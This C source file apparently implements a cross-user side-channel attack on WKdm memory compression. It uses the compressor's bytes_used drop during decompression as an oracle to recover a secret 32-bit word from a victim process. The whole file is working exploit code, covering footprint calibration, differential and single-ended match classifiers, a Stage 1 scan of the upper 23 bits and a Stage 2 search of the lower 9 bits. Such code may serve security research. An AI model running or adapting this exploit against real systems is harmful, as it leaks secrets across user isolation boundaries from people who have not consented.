/* attack_stages.c - Cross-UID WKdm decompression-oracle stages.
 *
 * Mirrors the structure of compression-side attack_stages.c. The oracle
 * primitives differ (we observe the bytes_used drop on decompression rather
 * than the bytes-compressed step on eviction), but Stage 2 calibration uses
 * the same DP change-making (solver.h) and binary-search FindPrefix.
 *
 * Oracle flow per classification round (classify_decomp_diff):
 *   1. Send reference prefix (guaranteed NOMATCH) -> wait -> trigger READ ->
 *      record cumulative bytes_used drop ref_cumul.
 *   2. Send candidate prefix -> wait -> trigger READ -> record cand_cumul.
 *   3. diff = cand_cumul - ref_cumul cancels the victim's code/stack
 *      footprint C; classify by sign.
 */

#include <assert.h>
#include <limits.h>
#include <stdatomic.h>
#include <string.h>
#include <time.h>

#include "attack.h"
#include "solver.h"

/* Set WKDM_VERBOSE=1 to print per-round raw drop values. */
static int g_verbose = 0;

/* Victim code/stack footprint C (bytes) measured by calibrate_victim_footprint().
 * When the read trigger fires, the victim's code and stack pages decompress
 * alongside the data page; total drop = C + data_delta.
 * Fixed-once for absolute classification (poll_decomp_raw); for differential
 * classification it cancels and only acts as a sanity bound. */
static int64_t g_victim_footprint = 0;

/* Stage 2 / calibration tunables (decompression-specific). */
#define STAGE2_PARTIAL_SUFFIX   0x49u
#define STAGE2_FILLER_ATTEMPTS  3
#define CAL_MIN_VOTES           5     /* minimum samples for median / majority vote */

/* Data-page contribution sanity bounds (bytes). Below: page wasn't compressed
 * yet (still resident); above: background noise contaminated the measurement. */
#define CAL_MIN_DATA_BYTES   64
#define CAL_MAX_DATA_BYTES   1024

#define DROP_POLL_NS         (10000000ULL)   /* 10 ms - decompression takes ~20 us */
#define SETTLE_NS            (500000L)       /* 500 us settle for data page to fault in */
#define DRAIN_NS             (2000000L)      /* 2 ms drain in-flight kernel events */

/* Stage 1 footprint-calibration tunables. */
#define CALIB_TOTAL   10
#define CALIB_WARMUP   5

/* =========================================================================
 * Decompression oracle primitives
 * ========================================================================= */

/*
 * Send a read trigger and return the cumulative bytes_used drop (C + data).
 * Caller must already have sent the probe prefix. Pauses workers for a
 * clean window, snapshots bytes_used, triggers READ, polls for a drop,
 * settles, then resumes. Returns INT64_MIN on I/O failure.
 */
static int64_t poll_decomp_cumul(int sock_fd, pressure_t* p, uint64_t comp_wait_ns) {
  struct timespec wait = {
    .tv_sec  = (time_t)(comp_wait_ns / 1000000000ULL),
    .tv_nsec = (long)  (comp_wait_ns % 1000000000ULL),
  };
  nanosleep(&wait, NULL);

  pause_workers(p);
  { struct timespec d = {0, DRAIN_NS}; nanosleep(&d, NULL); }

  uint64_t bused_before = get_compressor_bytes_used();

  uint16_t zero = 0;
  if (protocol_write_all(sock_fd, &zero, sizeof(zero)) < 0) {
    resume_workers(p);
    return INT64_MIN;
  }

  /* Phase A: wait for any drop (code/stack decompressed). */
  uint64_t drop_end = now_ns() + DROP_POLL_NS;
  while (now_ns() < drop_end) {
    int64_t d = (int64_t)(bused_before - get_compressor_bytes_used());
    if (d > 0) break;
  }

  /* Phase B: short settle so the data page also faults in and decompresses. */
  { struct timespec s = {0, SETTLE_NS}; nanosleep(&s, NULL); }

  /* Phase C: cumulative drop. */
  int64_t cumul_drop = (int64_t)(bused_before - get_compressor_bytes_used());

  uint8_t ack;
  (void)read(sock_fd, &ack, 1);
  resume_workers(p);

  return cumul_drop;
}

/*
 * Differential classification for a single probe.
 *
 * For each retry: send the (NOMATCH) reference prefix, then the candidate.
 * diff = cand_cumul - ref_cumul. C cancels in the difference, so MATCH
 * shows up as -(nomatch_delta - match_delta) and NOMATCH as ~0.
 */
static int classify_decomp_diff(const attack_ctx_t* ctx, pressure_t* p,
                                 const uint32_t* probe_prefix, int probe_len,
                                 const uint32_t* ref_prefix,
                                 int retries, int match_delta, int nomatch_delta,
                                 int decision_margin, uint64_t comp_wait_ns) {
  int match_votes = 0, nomatch_votes = 0;
  int required_lead = decision_margin + (decision_margin == 0);
  int64_t threshold = -((int64_t)(nomatch_delta - match_delta) / 2);

  assert(probe_len <= VICTIM_POS);

  for (int r = 0; r < retries; r++) {
    if (attacker_send_prefix(ctx->sock_fd, ref_prefix, (uint16_t)probe_len) < 0)
      return CLASSIFY_UNKNOWN;
    int64_t ref_cumul = poll_decomp_cumul(ctx->sock_fd, p, comp_wait_ns);
    if (ref_cumul == INT64_MIN) return CLASSIFY_UNKNOWN;

    if (attacker_send_prefix(ctx->sock_fd, probe_prefix, (uint16_t)probe_len) < 0)
      return CLASSIFY_UNKNOWN;
    int64_t cand_cumul = poll_decomp_cumul(ctx->sock_fd, p, comp_wait_ns);
    if (cand_cumul == INT64_MIN) return CLASSIFY_UNKNOWN;

    /* Guard A: implausibly small cumul means the data page wasn't compressed
     * (only code/stack decompressed) - skip and retry.
     * Guard B: implausibly large |diff| means a background event fired during
     * one of the two measurements - drop the sample so a noise spike can't
     * push the vote count to a false NOMATCH. A legitimate diff is in
     * {-(nomatch_delta - match_delta), 0}, so we cap at one nomatch_delta. */
    int64_t min_valid = (int64_t)match_delta;
    int64_t max_diff_mag = (int64_t)nomatch_delta;
    int64_t diff = cand_cumul - ref_cumul;
    int64_t abs_diff = diff < 0 ? -diff : diff;
    if (ref_cumul < min_valid || cand_cumul < ref_cumul - (int64_t)nomatch_delta || abs_diff > max_diff_mag) {
      if (g_verbose)
        fprintf(stderr, "[verbose] diff r=%d: ref=%lld cand=%lld diff=%lld SKIP\n",
                r, (long long)ref_cumul, (long long)cand_cumul, (long long)diff);
      continue;
    }

    if (g_verbose)
      fprintf(stderr, "[verbose] diff r=%d: ref=%lld cand=%lld diff=%lld -> %s\n",
              r, (long long)ref_cumul, (long long)cand_cumul, (long long)diff,
              diff < threshold ? "MATCH" : "NOMATCH");

    if (diff < threshold) match_votes++;
    else                  nomatch_votes++;

    if (match_votes   >= nomatch_votes + required_lead) return CLASSIFY_MATCH;
    if (nomatch_votes >= match_votes   + required_lead) return CLASSIFY_NOMATCH;
  }
  return CLASSIFY_UNKNOWN;
}

/* Vote on diff = cand - ref: +1 MATCH (diff == -gap), -1 NOMATCH (diff == 0), 0 skip. */
static int classify_window(int64_t diff, int match_delta, int nomatch_delta) {
  int64_t gap = (int64_t)(nomatch_delta - match_delta);
  if (diff >= -gap - gap / 2 && diff < -gap / 2) return 1;
  if (diff >= -gap / 4 && diff <= gap / 4) return -1;
  return 0;
}

#define SE_REANCHOR_SKIPS 2   /* consecutive skips before re-measuring ref_prefix */
#define SE_CONFIRM_MARGIN 2   /* differential vote lead required to confirm a MATCH */

/*
 * Single-ended classification: one poll per vote against a stored NOMATCH
 * baseline *ref (C + nomatch_delta). The baseline is re-measured from
 * ref_prefix after SE_REANCHOR_SKIPS skips in a row. A MATCH is confirmed with
 * classify_decomp_diff before it is returned.
 */
static int classify_decomp_single(const attack_ctx_t* ctx, pressure_t* p,
                                  const uint32_t* probe_prefix, int probe_len,
                                  const uint32_t* ref_prefix, int64_t* ref,
                                  int retries, int match_delta, int nomatch_delta,
                                  int decision_margin, uint64_t comp_wait_ns) {
  int match_votes = 0, nomatch_votes = 0, skips = 0;
  int required_lead = decision_margin + (decision_margin == 0);

  assert(probe_len <= VICTIM_POS);

  for (int r = 0; r < retries; r++) {
    const uint32_t* send = skips >= SE_REANCHOR_SKIPS ? ref_prefix : probe_prefix;
    if (attacker_send_prefix(ctx->sock_fd, send, (uint16_t)probe_len) < 0)
      return CLASSIFY_UNKNOWN;
    int64_t cumul = poll_decomp_cumul(ctx->sock_fd, p, comp_wait_ns);
    if (cumul == INT64_MIN) return CLASSIFY_UNKNOWN;

    if (send == ref_prefix) {
      if (cumul >= (int64_t)match_delta) *ref = cumul;
      skips = 0;
      continue;
    }

    int vote = classify_window(cumul - *ref, match_delta, nomatch_delta);
    if (g_verbose)
      fprintf(stderr, "[verbose] se r=%d: ref=%lld cand=%lld -> %s\n", r, (long long)*ref,
              (long long)cumul, vote > 0 ? "MATCH" : vote < 0 ? "NOMATCH" : "SKIP");
    if (vote == 0) { skips++; continue; }
    skips = 0;

    if (vote > 0) match_votes++;
    else          nomatch_votes++;

    if (match_votes >= nomatch_votes + required_lead) {
      int conf = classify_decomp_diff(ctx, p, probe_prefix, probe_len, ref_prefix, retries,
                                      match_delta, nomatch_delta, SE_CONFIRM_MARGIN, comp_wait_ns);
      if (conf != CLASSIFY_MATCH) {
        /* Rejected MATCH means a stale baseline, re-anchor before returning. */
        if (attacker_send_prefix(ctx->sock_fd, ref_prefix, (uint16_t)probe_len) < 0)
          return CLASSIFY_UNKNOWN;
        int64_t r2 = poll_decomp_cumul(ctx->sock_fd, p, comp_wait_ns);
        if (r2 != INT64_MIN && r2 >= (int64_t)match_delta) *ref = r2;
      }
      return conf;
    }
    if (nomatch_votes >= match_votes + required_lead) return CLASSIFY_NOMATCH;
  }
  return CLASSIFY_UNKNOWN;
}

/* =========================================================================
 * Stage 1 - recover upper 23 bits
 * ========================================================================= */

#define STAGE1_BIT9_MASK   0x200u

static inline uint32_t make_stage1_probe(uint32_t upper22_shifted, int bit9) {
  return (upper22_shifted & WK_HIGH_BITS_MASK)
       | ((uint32_t)(bit9 != 0) << 9)
       | ATTACK_STAGE1_PROBE_LOW_BITS;
}

/* Stage 1 filler: N MISS words with distinct upper-22 prefixes; bit9 toggled
 * to be the opposite of the candidate probes' bit9 so filler words can never
 * collide with probe candidates in the same bucket. */
static void generate_stage1_filler(uint32_t* out, int count, int filler_bit9) {
  for (int i = 0; i < count; i++) {
    uint32_t nibble = (uint32_t)(i % 16);
    uint32_t hi_val = (nibble << 4) | nibble;
    uint32_t prefix = (uint32_t)(i / 16) + 1;
    out[i] = (prefix << 18) | (hi_val << 10) | (filler_bit9 ? STAGE1_BIT9_MASK : 0u);
  }
}

static void build_stage1_group_candidates(uint32_t* candidates, uint32_t group, int bit9) {
  for (int slot = 0; slot < ATTACK_MULTI_K; slot++) {
    uint32_t upper22 = (group * ATTACK_MULTI_K) + (uint32_t)slot;
    candidates[slot] = make_stage1_probe(upper22 << 10, bit9);
  }
}

/* Probe prefix length for Stage 1 (multi_filler + MULTI_K candidates). */
#define STAGE1_PROBE_LEN (ATTACK_MULTI_FILLER + ATTACK_MULTI_K)

/* =========================================================================
 * Victim footprint calibration
 * =========================================================================
 * When the attacker sends a read trigger, the victim wakes from blocking
 * read() and decompresses its code and stack pages alongside the data page.
 * Total drop = victim_footprint_C + data_page_size.
 *
 * Measure C by sending a known NOMATCH probe (group=0, upper22 < 16 - a real
 * secret with upper22 >= 16 cannot match) and observing the drop.
 *   C = median(drop) - ATTACK_NOMATCH_DELTA
 * ========================================================================= */
static int64_t calibrate_victim_footprint(const attack_ctx_t* ctx, pressure_t* p,
                                           uint64_t comp_wait_ns) {
  const int probe_len = ATTACK_MULTI_FILLER + ATTACK_MULTI_K;
  uint32_t probe[ATTACK_MULTI_FILLER + ATTACK_MULTI_K];

  /* MISS filler: all words hash to bucket 0. */
  for (int i = 0; i < ATTACK_MULTI_FILLER; i++) {
    uint32_t n = (uint32_t)(i % 16);
    probe[i] = (1u << 18) | ((n | (n << 4)) << 10);
  }
  /* Candidates: upper22 = 0..15, bit9=0, lower9=1. */
  for (int s = 0; s < ATTACK_MULTI_K; s++) {
    probe[ATTACK_MULTI_FILLER + s] = (((uint32_t)s << 10) & WK_HIGH_BITS_MASK) | 1u;
  }

  int64_t drops[CALIB_TOTAL - CALIB_WARMUP];
  int n_valid = 0;

  for (int r = 0; r < CALIB_TOTAL; r++) {
    if (attacker_send_prefix(ctx->sock_fd, probe, (uint16_t)probe_len) < 0) continue;
    int64_t cumul = poll_decomp_cumul(ctx->sock_fd, p, comp_wait_ns);
    if (cumul == INT64_MIN) continue;

    if (g_verbose)
      fprintf(stderr, "[verbose] calibration r=%d drop=%lld%s\n",
              r, (long long)cumul, r < CALIB_WARMUP ? " (warmup)" : "");

    if (r >= CALIB_WARMUP && cumul >= ATTACK_NOMATCH_DELTA)
      drops[n_valid++] = cumul;
  }

  if (n_valid == 0) {
    LOG_WARN("Calibration: no valid drops; using bare data-page deltas\n");
    g_victim_footprint = 0;
    return 0;
  }

  /* Median of observed drops. */
  for (int i = 0; i < n_valid - 1; i++)
    for (int j = i + 1; j < n_valid; j++)
      if (drops[j] < drops[i]) { int64_t t = drops[i]; drops[i] = drops[j]; drops[j] = t; }
  int64_t median_drop = drops[n_valid / 2];
  int64_t C = median_drop - ATTACK_NOMATCH_DELTA;
  LOG_INFO("Calibration: victim footprint C=%lld bytes (from median nomatch drop=%lld)\n",
           (long long)C, (long long)median_drop);
  g_victim_footprint = C;
  return C;
}

int run_stage1(const attack_ctx_t* ctx, pressure_t* p, int retries, int decision_margin,
               uint32_t scan_lo_upper22, uint32_t scan_hi_upper22,
               uint64_t comp_wait_ns, stage1_result_t* result) {
  memset(result, 0, sizeof(*result));
  result->recovered_bit9 = -1;

  uint64_t stage1_start = now_ns();

  uint32_t multi_filler[STAGE1_BIT9_PASSES][ATTACK_MULTI_FILLER];
  generate_stage1_filler(multi_filler[0], ATTACK_MULTI_FILLER, 1);
  generate_stage1_filler(multi_filler[1], ATTACK_MULTI_FILLER, 0);

  /* Calibrate victim code/stack footprint; sets g_victim_footprint. */
  uint64_t cal_start = now_ns();
  calibrate_victim_footprint(ctx, p, comp_wait_ns);
  uint64_t cal_ns = now_ns() - cal_start;

  uint32_t group_lo = scan_lo_upper22 / ATTACK_MULTI_K;
  uint32_t group_hi = scan_hi_upper22 / ATTACK_MULTI_K + 1;
  uint32_t group_count = group_hi - group_lo;
  uint32_t approx_candidates = group_count * ATTACK_MULTI_K * STAGE1_BIT9_PASSES;

  LOG_INFO("Stage 1 group range: %u..%u (%u groups, ~%u candidates)\n",
           group_lo, group_hi, group_count, approx_candidates);
  LOG_INFO("Stage 1 oracle: bare match=%d nomatch=%d; combined match=%lld nomatch=%lld\n",
           ATTACK_MATCH_DELTA, ATTACK_NOMATCH_DELTA,
           (long long)(ATTACK_MATCH_DELTA + g_victim_footprint),
           (long long)(ATTACK_NOMATCH_DELTA + g_victim_footprint));

  /* Pick a guaranteed-NOMATCH reference group outside the scan range so the
   * differential reference cancels C without ever hitting a real MATCH. */
  uint32_t ref_group_lo;
  if (scan_lo_upper22 >= ATTACK_MULTI_K) {
    ref_group_lo = 0;
  } else {
    const uint32_t max_upper22 = (1u << 22) - 1u;
    uint32_t hi_plus = scan_hi_upper22 + 1u;
    ref_group_lo = (hi_plus + ATTACK_MULTI_K - 1u <= max_upper22) ? hi_plus / ATTACK_MULTI_K : 0;
  }

  for (int bit9 = 0; bit9 < STAGE1_BIT9_PASSES && !result->found; bit9++) {
    LOG_INFO("bit9=%d pass\n", bit9);

    uint32_t group_probe[STAGE1_PROBE_LEN];
    memcpy(group_probe, multi_filler[bit9], ATTACK_MULTI_FILLER * sizeof(uint32_t));

    uint32_t group_ref_probe[STAGE1_PROBE_LEN];
    memcpy(group_ref_probe, multi_filler[bit9], ATTACK_MULTI_FILLER * sizeof(uint32_t));
    {
      uint32_t ref_candidates[ATTACK_MULTI_K];
      build_stage1_group_candidates(ref_candidates, ref_group_lo, bit9);
      memcpy(group_ref_probe + ATTACK_MULTI_FILLER, ref_candidates,
             ATTACK_MULTI_K * sizeof(uint32_t));
    }

    /* Single probe buffer: pure filler (used as both probe substrate and
     * NOMATCH reference). The candidate is patched in at position
     * ATTACK_FIND_PREFIX_WORDS for each candidate slot. */
    uint32_t single_probe[STAGE1_PROBE_LEN];
    uint32_t ref_probe[STAGE1_PROBE_LEN];
    generate_stage1_filler(single_probe, STAGE1_PROBE_LEN, bit9);
    memcpy(ref_probe, single_probe, sizeof(ref_probe));

    int64_t group_ref  = g_victim_footprint + ATTACK_NOMATCH_DELTA;
    int64_t single_ref = g_victim_footprint + ATTACK_NOMATCH_DELTA;

    for (uint32_t group_idx = 0; group_idx < group_count && !result->found; group_idx++) {
      uint32_t group = group_lo + group_idx;

      uint32_t candidates[ATTACK_MULTI_K];
      build_stage1_group_candidates(candidates, group, bit9);
      memcpy(group_probe + ATTACK_MULTI_FILLER, candidates, ATTACK_MULTI_K * sizeof(uint32_t));

      result->groups_tested++;
      result->stats.candidates_tested += ATTACK_MULTI_K;

      int group_res = classify_decomp_single(ctx, p,
                                           group_probe, STAGE1_PROBE_LEN,
                                           group_ref_probe, &group_ref,
                                           retries, ATTACK_MATCH_DELTA, ATTACK_NOMATCH_DELTA,
                                           decision_margin, comp_wait_ns);

      /* On UNKNOWN, refresh footprint and retry once with double retries.
       * UNKNOWN means too many SKIPs (page-not-compressed) or split votes -
       * a fresh calibration plus more samples usually resolves it without
       * mistaking a real MATCH for NOMATCH and skipping the group. */
      if (group_res == CLASSIFY_UNKNOWN) {
        LOG_WARN("Group classification UNKNOWN at group=0x%X bit9=%d; retrying\n", group, bit9);
        calibrate_victim_footprint(ctx, p, comp_wait_ns);
        group_res = classify_decomp_single(ctx, p,
                                         group_probe, STAGE1_PROBE_LEN,
                                         group_ref_probe, &group_ref,
                                         retries * 2, ATTACK_MATCH_DELTA, ATTACK_NOMATCH_DELTA,
                                         decision_margin, comp_wait_ns);
      }

      if (group_res == CLASSIFY_MATCH) {
        LOG_INFO("Group match at group=0x%X bit9=%d; testing candidates...\n", group, bit9);

        for (int slot = 0; slot < ATTACK_MULTI_K && !result->found; slot++) {
          uint32_t upper22 = (group * ATTACK_MULTI_K) + (uint32_t)slot;
          uint32_t probe_word = make_stage1_probe(upper22 << 10, bit9);

          single_probe[ATTACK_FIND_PREFIX_WORDS] = probe_word;

          result->stats.candidates_tested++;

          int single_res = classify_decomp_single(ctx, p,
                                                single_probe, STAGE1_PROBE_LEN,
                                                ref_probe, &single_ref,
                                                retries, ATTACK_MATCH_DELTA, ATTACK_NOMATCH_DELTA,
                                                decision_margin, comp_wait_ns);
          if (single_res == CLASSIFY_MATCH) {
            result->found = 1;
            result->recovered_upper = upper22 << 10;
            result->recovered_bit9 = bit9;
            LOG_INFO("Match at upper22=0x%X bit9=%d (slot %d)\n", upper22, bit9, slot);
          }
        }

        if (!result->found) {
          LOG_WARN("group matched, but no individual candidate matched\n");
        }
      }

      if (result->groups_tested % STAGE1_PROGRESS_INTERVAL == 0) {
        double elapsed = (double)(now_ns() - stage1_start) / 1e9;
        LOG_PROGRESS("Progress: groups=%d candidates=%d (%.1fs, %.1f groups/sec)\n",
                     result->groups_tested, result->stats.candidates_tested,
                     elapsed, result->groups_tested / elapsed);
      }
    }
  }

  uint64_t total_ns = now_ns() - stage1_start;
  result->stats.calibration_s = (double)cal_ns / 1e9;
  result->stats.elapsed_s = (double)(total_ns - cal_ns) / 1e9;
  return result->found ? 0 : -1;
}

/* =========================================================================
 * Stage 2 - recover lower 9 bits via FindPrefix calibration
 * =========================================================================
 * Uses the same DP change-making as compression (solver.h's prefix_decompose
 * + build_prefix_filler). The oracle primitive (cal_measure_data_bytes)
 * differs: it triggers READ and reads the bytes_used drop, then subtracts
 * g_victim_footprint to recover the data-page contribution.
 * ========================================================================= */

/*
 * Calibration primitive: send [filler | probe], wait, trigger READ, read the
 * cumulative bytes_used drop, subtract g_victim_footprint to recover the
 * data-page size in bytes. Returns -1 if measurement is out of valid range.
 */
static int64_t cal_measure_data_bytes(const attack_ctx_t *ctx, pressure_t *p,
                                       const uint32_t *prefix, int len,
                                       uint64_t comp_wait_ns) {
  if (attacker_send_prefix(ctx->sock_fd, prefix, (uint16_t)len) < 0) return -1;
  int64_t cumul = poll_decomp_cumul(ctx->sock_fd, p, comp_wait_ns);
  if (cumul == INT64_MIN) return -1;
  int64_t data_bytes = cumul - g_victim_footprint;
  if (data_bytes < CAL_MIN_DATA_BYTES) return -1;
  if (data_bytes > CAL_MAX_DATA_BYTES) return -1;
  return data_bytes;
}

static inline size_t bytes_to_chunks(int64_t b) { return (size_t)((b + 63) / 64); }

/* Median of N pool-step samples for a fixed prefix. Returns 0 on failure. */
static size_t cal_measure_chunks(const attack_ctx_t *ctx, pressure_t *p,
                                  const uint32_t *prefix, int len,
                                  uint64_t comp_wait_ns) {
  size_t samples[CAL_N_RETRIES];
  int n = 0;
  for (int i = 0; i < CAL_N_RETRIES && n < CAL_MIN_VOTES; i++) {
    int64_t d = cal_measure_data_bytes(ctx, p, prefix, len, comp_wait_ns);
    if (d > 0) samples[n++] = bytes_to_chunks(d);
  }
  if (n == 0) return 0;
  for (int i = 1; i < n; i++) {
    size_t k = samples[i]; int j = i - 1;
    while (j >= 0 && samples[j] > k) { samples[j + 1] = samples[j]; j--; }
    samples[j + 1] = k;
  }
  return samples[n / 2];
}

/* Send length for filler-calibration probes. Always send a fixed total of
 * CAL_MAX_FILLER+1 words, zero-padded between filler and probe - this resets
 * the page positions [filler_len .. CAL_SEND_LEN-1] so measurements aren't
 * contaminated by stale content from a previous probe. */
#define CAL_SEND_LEN (CAL_MAX_FILLER + 1)

/* Build [filler(target) | <zero-pad> | probe@end] and measure its compressed
 * size in chunks. Probe always lands at position CAL_MAX_FILLER so the
 * total send length is constant.
 * Returns 0 if target is infeasible or the measurement failed. */
static size_t measure_target_chunks(const attack_ctx_t *ctx, pressure_t *p,
                                     int target, int bucket, int filler_bit9,
                                     const uint32_t *probe, int probe_len,
                                     uint64_t comp_wait_ns) {
  wkdm_packet_counts_t counts;
  if (!prefix_decompose(target, &counts)) return 0;
  uint32_t send_buf[CAL_SEND_LEN] = {0};
  int flen = build_prefix_filler(&counts, bucket, filler_bit9, send_buf);
  assert(flen <= CAL_MAX_FILLER);
  assert(probe_len == 1);
  send_buf[CAL_MAX_FILLER] = probe[0];
  return cal_measure_chunks(ctx, p, send_buf, CAL_SEND_LEN, comp_wait_ns);
}

/*
 * Find nearest decomposable target to `mid` within (lo, hi). Searches the
 * sequence mid+0, mid+/-2, mid+/-4, ..., mid+/-18 and returns the first hit.
 * Returns -1 if none found.
 */
static int find_feasible_near(int mid, int lo, int hi) {
  for (int step = 0; step <= 18; step += 2) {
    for (int sign = 1; sign >= -1; sign -= 2) {
      int test = mid + sign * step;
      wkdm_packet_counts_t tc;
      if (test > lo && test < hi && prefix_decompose(test, &tc)) return test;
      if (step == 0) break;
    }
  }
  return -1;
}

/*
 * Binary search for smallest feasible target where [filler(T) | probe]
 * crosses `threshold`. Returns converged hi, -1 on failure.
 */
static int cal_bsearch(const attack_ctx_t *ctx, pressure_t *p, int bucket, int filler_bit9,
                       const uint32_t *probe, int probe_len, size_t threshold,
                       int lo_target, int hi_target, uint64_t comp_wait_ns, int *queries) {
  int lo = lo_target, hi = hi_target;
  while (hi - lo > 2) {
    int mid = ((lo + hi) / 2) & ~1;
    int target = find_feasible_near(mid, lo, hi);
    if (target < 0) { lo = mid; continue; }

    (*queries)++;
    size_t chunks = measure_target_chunks(ctx, p, target, bucket, filler_bit9, probe, probe_len, comp_wait_ns);
    if (chunks == 0) { lo = mid; continue; }
    if (chunks > threshold) hi = target;
    else lo = target;
  }
  return hi;
}

/*
 * Calibrate a Stage 2 filler so that [filler | probe] lands just past a
 * 64-byte pool boundary. The MATCH outcome (probe encoded as EXACT) falls
 * one bucket below the calibrated hi.
 *
 * Refreshes g_victim_footprint first because Stage 1 runs for tens of seconds
 * under pressure, during which the victim's anon footprint may drift.
 */
static int find_filler(const attack_ctx_t *ctx, pressure_t *p,
                       const uint32_t *probe, int probe_len,
                       int bucket, int filler_bit9,
                       uint64_t comp_wait_ns,
                       uint32_t *filler_out, calibration_t *cal) {
  memset(cal, 0, sizeof(*cal));

  /* Refresh C - Stage 1 leaves it stale. */
  calibrate_victim_footprint(ctx, p, comp_wait_ns);

  int queries = 2;

  /* Anchor the bsearch: measure at both endpoints and verify a transition. */
  size_t chunks_floor = measure_target_chunks(ctx, p, CAL_DENSE_MIN, bucket, filler_bit9,
                                              probe, probe_len, comp_wait_ns);
  size_t chunks_max   = measure_target_chunks(ctx, p, CAL_MAX_TARGET, bucket, filler_bit9,
                                              probe, probe_len, comp_wait_ns);
  if (chunks_floor == 0 || chunks_max == 0 || chunks_max <= chunks_floor) {
    LOG_WARN("find_filler: no transition in [%d, %d] (floor=%zu, max=%zu)\n",
             CAL_DENSE_MIN, CAL_MAX_TARGET, chunks_floor, chunks_max);
    return -1;
  }
  LOG_INFO("find_filler: chunks_floor(T=%d)=%zu\n", CAL_DENSE_MIN, chunks_floor);

  int hi = cal_bsearch(ctx, p, bucket, filler_bit9, probe, probe_len, chunks_floor,
                       CAL_DENSE_MIN, CAL_MAX_TARGET, comp_wait_ns, &queries);
  if (hi < 0) return -1;

  wkdm_packet_counts_t counts;
  if (!prefix_decompose(hi, &counts)) {
    LOG_WARN("find_filler: hi=%d not decomposable\n", hi);
    return -1;
  }
  int flen = build_prefix_filler(&counts, bucket, filler_bit9, filler_out);
  assert(flen <= CAL_MAX_FILLER);
  assert(probe_len == 1);

  uint32_t send_buf[CAL_SEND_LEN] = {0};
  memcpy(send_buf, filler_out, (size_t)flen * sizeof(uint32_t));
  send_buf[CAL_MAX_FILLER] = probe[0];
  size_t chunks_hi = cal_measure_chunks(ctx, p, send_buf, CAL_SEND_LEN, comp_wait_ns);
  queries++;
  if (chunks_hi == 0) { LOG_WARN("find_filler: chunks_hi measurement failed\n"); return -1; }

  cal->counts        = counts;
  cal->nomatch_delta = (int)(chunks_hi * 64);
  cal->match_delta   = (int)((chunks_hi > 0 ? chunks_hi - 1 : 0) * 64);
  LOG_INFO("find_filler: hi=%d M=%d P=%d E=%d Z=%d bucket=%d bit9=%d (%d words, %d queries) match=%d nomatch=%d\n",
           hi, counts.miss, counts.partial, counts.exact, counts.zero,
           bucket, filler_bit9, flen, queries, cal->match_delta, cal->nomatch_delta);
  return 0;
}

int run_stage2(const attack_ctx_t* ctx, pressure_t* p, int retries, int decision_margin,
               uint32_t recovered_upper, int recovered_bit9, uint64_t comp_wait_ns,
               stage2_result_t* result) {
  memset(result, 0, sizeof(*result));

  uint32_t stage2_upper = recovered_upper | ((uint32_t)recovered_bit9 << 9);
  int stage2_bucket = WK_HASH(stage2_upper);

  uint64_t cal_start = now_ns();
  uint32_t filler_words[CAL_MAX_FILLER];
  uint32_t probe[1] = { stage2_upper | STAGE2_EXACT_SUFFIX };

  /* Filler bit9 is the opposite of the probe's bit9, matching compression-side
   * convention. With low9=0 in solver.h's filler this only affects collision
   * resistance, not measured deltas. */
  int filler_bit9 = !recovered_bit9;
  int cal_rc = -1;
  /* Retry: a single noisy footprint calibration must not abort Stage 2. */
  for (int attempt = 1; attempt <= STAGE2_FILLER_ATTEMPTS && cal_rc < 0; attempt++) {
    cal_rc = find_filler(ctx, p, probe, 1, stage2_bucket, filler_bit9,
                         comp_wait_ns, filler_words, &result->calibration);
    if (cal_rc < 0) LOG_WARN("find_filler attempt %d/%d failed\n", attempt, STAGE2_FILLER_ATTEMPTS);
  }
  result->stats.calibration_s = (double)(now_ns() - cal_start) / 1e9;
  if (cal_rc < 0) return -1;

  int filler_len = wkdm_total_packets(&result->calibration.counts);

  result->recovered_word = stage2_upper;

  /* Use the same fixed-length layout as calibration:
   *   [filler @ 0..filler_len-1 | zeros | probe @ CAL_MAX_FILLER]
   * so per-candidate probes have the same page composition as the find_filler
   * measurement that produced match_delta/nomatch_delta. */
  uint32_t probe_prefix[CAL_SEND_LEN];
  uint32_t ref_prefix[CAL_SEND_LEN];
  memset(probe_prefix, 0, sizeof(probe_prefix));
  memset(ref_prefix,   0, sizeof(ref_prefix));
  memcpy(probe_prefix, filler_words, (size_t)filler_len * sizeof(uint32_t));
  memcpy(ref_prefix,   filler_words, (size_t)filler_len * sizeof(uint32_t));
  /* Reference: same upper23 as secret, different lower9 -> PARTIAL at VICTIM_POS
   * -> nomatch_delta. C cancels in (cand_cumul - ref_cumul). */
  ref_prefix[CAL_MAX_FILLER] = stage2_upper | STAGE2_PARTIAL_SUFFIX;

  uint64_t stage2_start = now_ns();
  int64_t s2_ref = g_victim_footprint + result->calibration.nomatch_delta;

  for (uint32_t lower = 0; lower < STAGE2_LOWER_CANDIDATE_COUNT && !result->found; lower++) {
    uint32_t candidate = stage2_upper | lower;
    probe_prefix[CAL_MAX_FILLER] = candidate;
    result->stats.candidates_tested++;

    int class_res = classify_decomp_single(ctx, p, probe_prefix, CAL_SEND_LEN, ref_prefix,
                                         &s2_ref, retries, result->calibration.match_delta,
                                         result->calibration.nomatch_delta,
                                         decision_margin, comp_wait_ns);

    if (class_res == CLASSIFY_MATCH) {
      result->found = 1;
      result->recovered_word = candidate;
      LOG_INFO("Found lower=0x%03X\n", lower);
    }

    if (result->stats.candidates_tested % STAGE2_PROGRESS_INTERVAL == 0) {
      double elapsed = (double)(now_ns() - stage2_start) / 1e9;
      LOG_PROGRESS("Progress: %d/%u (%.1fs, %.1f/sec)\n",
                   result->stats.candidates_tested, STAGE2_LOWER_CANDIDATE_COUNT,
                   elapsed, result->stats.candidates_tested / elapsed);
    }
  }

  result->stats.elapsed_s = (double)(now_ns() - stage2_start) / 1e9;
  return result->found ? 0 : -1;
}

/* Verbosity hook for attacker.c main(). */
void attack_set_verbose(int v) { g_verbose = v; }
